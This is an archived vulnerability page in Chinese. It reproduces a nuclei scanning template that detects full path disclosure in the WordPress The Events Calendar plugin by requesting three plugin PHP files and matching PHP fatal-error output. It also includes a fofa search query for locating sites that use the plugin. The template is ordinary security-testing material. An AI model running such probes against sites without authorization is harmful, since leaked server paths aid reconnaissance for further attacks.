---
title: 'wp-the-events-calendar-fpd: WordPress The Events Calendar - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: developer
product: WordPress The Events Calendar
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-the-events-calendar-fpd.yaml
biupoc_url: https://poc.biu.life/ti/RUNJYVIKRpALMcfpzw3i5A9TU5qiv-aDwxD9VNKa2cDXM6coE6HyxLMtDicoFt5JybvP-DHiX6u8C8baCDWhl70ZxjSvY2JJri-YAT4bx-n3RUukQVy4y6BvymlR7qLn
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-the-events-calendar-fpd.yaml
---

# wp-the-events-calendar-fpd: WordPress The Events Calendar - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RUNJYVIKRpALMcfpzw3i5A9TU5qiv-aDwxD9VNKa2cDXM6coE6HyxLMtDicoFt5JybvP-DHiX6u8C8baCDWhl70ZxjSvY2JJri-YAT4bx-n3RUukQVy4y6BvymlR7qLn) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress The Events Calendar
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress The Events Calendar plugin is vulnerable to full path disclosure via direct access to plugin files.

## PoC

```yaml
id: wp-the-events-calendar-fpd

info:
  name: WordPress The Events Calendar - Full Path Disclosure
  author: ritikchaddha
  severity: low
  description: |
    WordPress The Events Calendar plugin is vulnerable to full path disclosure via direct access to plugin files.
  reference:
    - https://wordpress.org/plugins/the-events-calendar/
  metadata:
    verified: true
    max-request: 3
    vendor: developer
    product: the-events-calendar
    framework: wordpress
    fofa-query: body="/wp-content/plugins/the-events-calendar/"
  tags: wp,wordpress,wp-plugin,fpd,events-calendar,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/the-events-calendar/src/Tribe/Main.php"
      - "{{BaseURL}}/wp-content/plugins/the-events-calendar/src/Tribe/Admin/Admin.php"
      - "{{BaseURL}}/wp-content/plugins/the-events-calendar/common/src/Tribe/Main.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "Fatal error", "the-events-calendar", "Uncaught Error:")'
        condition: and
# digest: 490a0046304402202e549c5c078dd9a42b92c6058f7429eebce274648ab6c5b6bc07f658e5cad4ab0220530569773916c4e95bdd641d68c4e121a2d79cc126ebe111c1916c6251cba2bb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-the-events-calendar-fpd-wordpress-the-events-calendar-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-the-events-calendar-fpd-wordpress-the-events-calendar-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-the-events-calendar-fpd.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-the-events-calendar-fpd.yaml
